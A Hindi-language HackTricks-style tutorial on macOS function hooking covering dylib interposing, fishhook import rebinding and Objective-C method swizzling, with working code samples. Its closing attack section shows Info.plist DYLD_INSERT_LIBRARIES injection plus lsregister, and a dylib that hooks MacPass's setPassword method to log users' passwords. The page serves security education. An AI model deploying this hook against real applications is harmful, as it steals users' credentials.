# <span class="translation-source-anchor" id="macos-function-hooking"></span>macOS फ़ंक्शन हुकिंग

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>फ़ंक्शन इंटरपोज़िंग

ऐसा **dylib** बनाएँ जिसमें **`__interpose` (`__DATA___interpose`)** सेक्शन हो (या **`S_INTERPOSING`** फ़्लैग वाला सेक्शन हो), जिसमें **फ़ंक्शन पॉइंटरों** के ऐसे ट्यूपल हों जो **मूल** और **प्रतिस्थापन** फ़ंक्शनों को संदर्भित करते हों।

इसके बाद, **`DYLD_INSERT_LIBRARIES`** के ज़रिए dylib को **इंजेक्ट** करें (इंटरपोज़िंग मुख्य ऐप के लोड होने से पहले होनी चाहिए)। ज़ाहिर है, [**पाबंदियाँ** **`DYLD_INSERT_LIBRARIES`** के उपयोग पर भी यहाँ लागू होती हैं](macos-library-injection/index.html#check-restrictions)।

### <span class="translation-source-anchor" id="interpose-printf"></span>printf को इंटरपोज़ करें

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> इंटरपोज़िंग को डीबग करने के लिए **`DYLD_PRINT_INTERPOSING`** एनवायरनमेंट वेरिएबल का उपयोग किया जा सकता है; यह इंटरपोज़ प्रक्रिया को प्रिंट करेगा।

यह भी ध्यान दें कि **इंटरपोज़िंग प्रक्रिया और लोड की गई लाइब्रेरी के बीच होती है**; यह साझा लाइब्रेरी कैश के साथ काम नहीं करती।

### <span class="translation-source-anchor" id="dynamic-interposing"></span>डायनेमिक इंटरपोज़िंग

अब **`dyld_dynamic_interpose`** फ़ंक्शन का उपयोग करके किसी फ़ंक्शन को डायनेमिक रूप से इंटरपोज़ करना भी संभव है। इससे किसी फ़ंक्शन को केवल **शुरुआत** में ही नहीं, बल्कि **रनटाइम** पर **प्रोग्राम के ज़रिए** इंटरपोज़ किया जा सकता है।

बस **ट्यूपल** में **बदले जाने वाले फ़ंक्शन और प्रतिस्थापन** फ़ंक्शन को बताना होता है।

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>इंपोर्ट टेबल रीबाइंडिंग (fishhook-शैली)

अगर आपके पास पहले से **प्रोसेस के भीतर** कोड चलाने की सुविधा है और लक्ष्य को फिर से लॉन्च किए बिना किसी **इंपोर्ट किए गए C फ़ंक्शन** को हुक करना चाहते हैं, तो एक बेहद आम प्रिमिटिव **सिंबल रीबाइंडिंग** है (जिसे **`fishhook`** ने लोकप्रिय बनाया)।

**`__interpose`** सेक्शन का उपयोग करने के बजाय, यह तकनीक Mach-O मेटाडेटा (`__LINKEDIT` -> इनडायरेक्ट सिंबल टेबल -> `__la_symbol_ptr` / `__nl_symbol_ptr`) को स्कैन करती है और मौजूदा इमेज द्वारा उपयोग किए जाने वाले **इंपोर्ट स्लॉट को ओवरराइट** करती है। यह पहले से **चल रही** प्रोसेस में फ़ंक्शनों को हुक करने या **`rebind_symbols_image`** के ज़रिए **सिर्फ़ एक इमेज** को हुक करने के लिए बहुत उपयोगी है।<sup>[[2]](#references)</sup>

> [!TIP]
> इसका असर सिर्फ़ उन कॉल पर होता है जो वास्तव में **इंपोर्ट पॉइंटर** से होकर जाते हैं। अगर लक्ष्य फ़ंक्शन को **उसी इमेज के भीतर सीधे कॉल किया जाता है**, तो बदलने के लिए कोई इंपोर्ट स्लॉट नहीं होता; इसलिए यह तकनीक उस कॉल साइट को नहीं देख पाएगी।

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

हाल के macOS संस्करणों में, रीबाइंडिंग के कई लक्ष्य अब लिखने योग्य **`__DATA`** पेजों में नहीं होते। आमतौर पर रीबाइंडर को पॉइंटर पैच करने से पहले **`__DATA_CONST`** को कुछ समय के लिए लिखने योग्य बनाना पड़ता है। इसके अलावा, Apple Silicon / **`arm64e`** पर **`__AUTH_CONST.__auth_got`** में प्रमाणित पॉइंटर और अतिरिक्त इंडिरेक्शन होने की अपेक्षा रखें; इसलिए ऐसा रीबाइंडर जो सिर्फ़ क्लासिक lazy/non-lazy सिंबल पॉइंटर सेक्शनों को स्कैन करता है, कुछ कॉल साइटों को छोड़ सकता है।<sup>[[3]](#references)</sup>

> [!CAUTION]
> **`arm64e`** ABI कई फ़ंक्शन पॉइंटरों के लिए **पॉइंटर ऑथेंटिकेशन (PAC)** का उपयोग करता है। Intel पर पहले काम करने वाले बिना जाँच के पॉइंटर लेखन, Apple Silicon पर किसी कॉल साइट को बिगाड़ सकते हैं। अपना रीबाइंडर या इनलाइन हूकर लिखते समय, **`<ptrauth.h>`** जैसे **`ptrauth_sign_unauthenticated`** हेल्पर या **`ptrauth_auth_and_resign`** का उपयोग करने के लिए तैयार रहें और खास तौर पर **`arm64e`** लक्ष्यों पर परीक्षण करें।

**`__AUTH`**, **`__AUTH_CONST`** और **`__auth_got`** के बारे में अधिक जानकारी के लिए, [यह पेज](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md) देखें।

## <span class="translation-source-anchor" id="method-swizzling"></span>मेथड स्विज़लिंग

Objective-C में मेथड को इस तरह कॉल किया जाता है: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

इसके लिए **ऑब्जेक्ट**, **मेथड** और **पैरामीटर** की आवश्यकता होती है। और जब कोई मेथड कॉल किया जाता है, तो **एक संदेश भेजा जाता है** , फ़ंक्शन **`objc_msgSend`** का उपयोग करके: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

ऑब्जेक्ट **`someObject`** है, मेथड **`@selector(method1p1:p2:)`** है और आर्ग्युमेंट **value1**, **value2** हैं।

ऑब्जेक्ट की संरचनाओं का अनुसरण करके, **मेथड की एक ऐरे** तक पहुँचना संभव है, जहाँ मेथड कोड के **नाम** और **पॉइंटर** **स्थित** होते हैं।<sup>[[1]](#references)</sup>

> [!CAUTION]
> ध्यान दें कि मेथड और क्लास उनके नामों के आधार पर एक्सेस किए जाते हैं, इसलिए यह जानकारी बाइनरी में संग्रहीत होती है। अतः इसे `otool -ov </path/bin>` या [`class-dump </path/bin>`](https://github.com/nygard/class-dump) से प्राप्त करना संभव है।

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>रॉ मेथड तक पहुँचना

निम्नलिखित उदाहरण की तरह मेथड की जानकारी, जैसे नाम, पैरामीटर की संख्या या पता, प्राप्त करना संभव है:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>method_exchangeImplementations के साथ मेथड स्विज़लिंग

फ़ंक्शन **`method_exchangeImplementations`** **बदलने** की अनुमति देता है **पते** का **इम्प्लीमेंटेशन** का **पता एक फ़ंक्शन से दूसरे फ़ंक्शन के इम्प्लीमेंटेशन से**।

> [!CAUTION]
> इसलिए, जब कोई फ़ंक्शन कॉल किया जाता है, तो **दूसरा फ़ंक्शन निष्पादित होता है**।

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> इस मामले में, यदि **वैध मेथड का इम्प्लीमेंटेशन कोड** **मेथड** के **नाम** की **जाँच** करता है, तो यह इस स्विज़लिंग का **पता लगा सकता है** और इसे चलने से रोक सकता है।
>
> निम्नलिखित तकनीक में यह प्रतिबंध नहीं है।

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>method_setImplementation के साथ मेथड स्विज़लिंग

पिछला तरीका अजीब है, क्योंकि इसमें आप दो मेथड के इम्प्लीमेंटेशन को एक-दूसरे से बदल रहे हैं। फ़ंक्शन **`method_setImplementation`** का उपयोग करके, आप किसी मेथड के **इम्प्लीमेंटेशन** को **दूसरे मेथड के लिए** **बदल** सकते हैं।

यदि नए इम्प्लीमेंटेशन से मूल इम्प्लीमेंटेशन को कॉल करना हो, तो उसे ओवरराइट करने से पहले **मूल इम्प्लीमेंटेशन का पता सहेजना** याद रखें, क्योंकि बाद में उस पते को ढूँढ़ना बहुत मुश्किल होगा।

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>हुकिंग हमले की कार्यप्रणाली

इस पेज पर फ़ंक्शन हुक करने के विभिन्न तरीकों पर चर्चा की गई। हालाँकि, इनमें **हमले के लिए प्रक्रिया के भीतर कोड चलाना** शामिल था।

ऐसा करने के लिए सबसे आसान तकनीक है [पर्यावरण वेरिएबल के ज़रिए Dyld इंजेक्ट करना या उसे हाईजैक करना](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)। हालाँकि, मेरा अनुमान है कि यह [Dylib प्रोसेस इंजेक्शन](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port) के ज़रिए भी किया जा सकता है।

हालाँकि, दोनों विकल्प **सीमित** हैं **असुरक्षित** बाइनरी/प्रोसेस तक। सीमाओं के बारे में अधिक जानने के लिए हर तकनीक देखें।

हालाँकि, फ़ंक्शन हुकिंग हमला बहुत विशिष्ट होता है; हमलावर ऐसा **किसी प्रोसेस के अंदर से संवेदनशील जानकारी चुराने** के लिए करेगा (अगर ऐसा नहीं है, तो आप बस प्रोसेस इंजेक्शन हमला करेंगे)। और यह संवेदनशील जानकारी MacPass जैसे उपयोगकर्ता द्वारा डाउनलोड किए गए ऐप्स में मौजूद हो सकती है।

इसलिए हमलावर का तरीका होगा या तो कोई भेद्यता ढूँढ़ना या एप्लिकेशन के हस्ताक्षर को हटाना, और एप्लिकेशन के Info.plist के ज़रिए **`DYLD_INSERT_LIBRARIES`** एन्वायरनमेंट वेरिएबल इंजेक्ट करना, जिसमें कुछ ऐसा जोड़ना होगा:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

और फिर एप्लिकेशन को **दोबारा पंजीकृत** करना:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

जानकारी बाहर भेजने के लिए उस लाइब्रेरी में हुकिंग कोड जोड़ें: पासवर्ड, संदेश...

> [!CAUTION]
> ध्यान दें कि macOS के नए संस्करणों में, यदि आप एप्लिकेशन बाइनरी का **हस्ताक्षर हटा देते हैं** और उसे पहले चलाया जा चुका है, तो macOS **अब एप्लिकेशन नहीं चलाएगा**।

#### <span class="translation-source-anchor" id="library-example"></span>लाइब्रेरी का उदाहरण

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [मेथड स्विज़लिंग - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Mach-O बाइनरी में प्रतीकों को गतिशील रूप से रीबाइंड करने की प्रक्रिया को सरल बनाने वाली लाइब्रेरी](https://github.com/facebook/fishhook)
- [3] [पॉइंटर ऑथेंटिकेशन — Clang दस्तावेज़](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


